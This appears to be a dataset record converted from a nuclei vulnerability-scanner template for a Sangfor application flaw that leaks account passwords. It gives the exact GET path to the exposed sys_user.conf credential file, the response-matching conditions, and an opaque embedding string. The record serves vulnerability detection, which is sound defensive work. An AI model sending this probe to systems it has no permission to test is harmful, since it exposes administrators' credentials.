# Slot: de1deada4923dbe7
## Domain
security/nuclei/high

## Invariant
Sangfor Application sys_user.conf Account Password Leakage

## Context
tags: lfi, sangfor, exposure, vuln
cwe: 
provenance: nuclei-templates/http/vulnerabilities/other/sangfor-sysuser-conf.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/tmp/updateme/sinfor/ad/sys/sys_user.conf']

## Gate
- word part=body values=['true', 'admin', '密码', '<?xml version='] cond=and
- status part=body values=[200] cond=or

## Embedding
/PHw8wjfDA8E8fTwGgEfCugIBAIJ/Rv65gYJ8/TdAvbtB/gO7/AKBAAL5/70/ff/AwMY+gUYAO4UAP//+Q3JC+8GDN8CAv4J5BUQEAAE+QwPJP74+wADBgsC8u8VFPsKGgPaf/sI+hANBAD0//kU4f7tFfwMAu8QE/8W/Q0GAxb5CwX9+uoFAPf+E/UD+QDwCRzzDvb2DA/v//38CQT6EAvz/R795/gB+/rx7+7i9/n6AgYI8/j2/QL7AvsHCvDx4/XwBO/7+PgXGPUFAQvy4wAC9Ar+EeIF+QIZ8Pr24pL8+/bz9fkIBAcfFfvoBgP/BgII9ugS8gsRJQL57g0ADPEA/vcRCP8ABPbkCgb1AfQLEQf8Gyfz7gvwFxAKE+gH7P3yFPH0Gwb4EQHz4/8ADgQD9fEs+xoe/gAC9fUHA5z9FAP2+RT55vr4EO/3AhoCChL58f4vAvsIBxkS/vkEEwX2BgnwBPv9HP8NE+IbAhf9CvUDFxEC/+wOBgz5B+z/

## Metadata
- source: marked
- severity: high
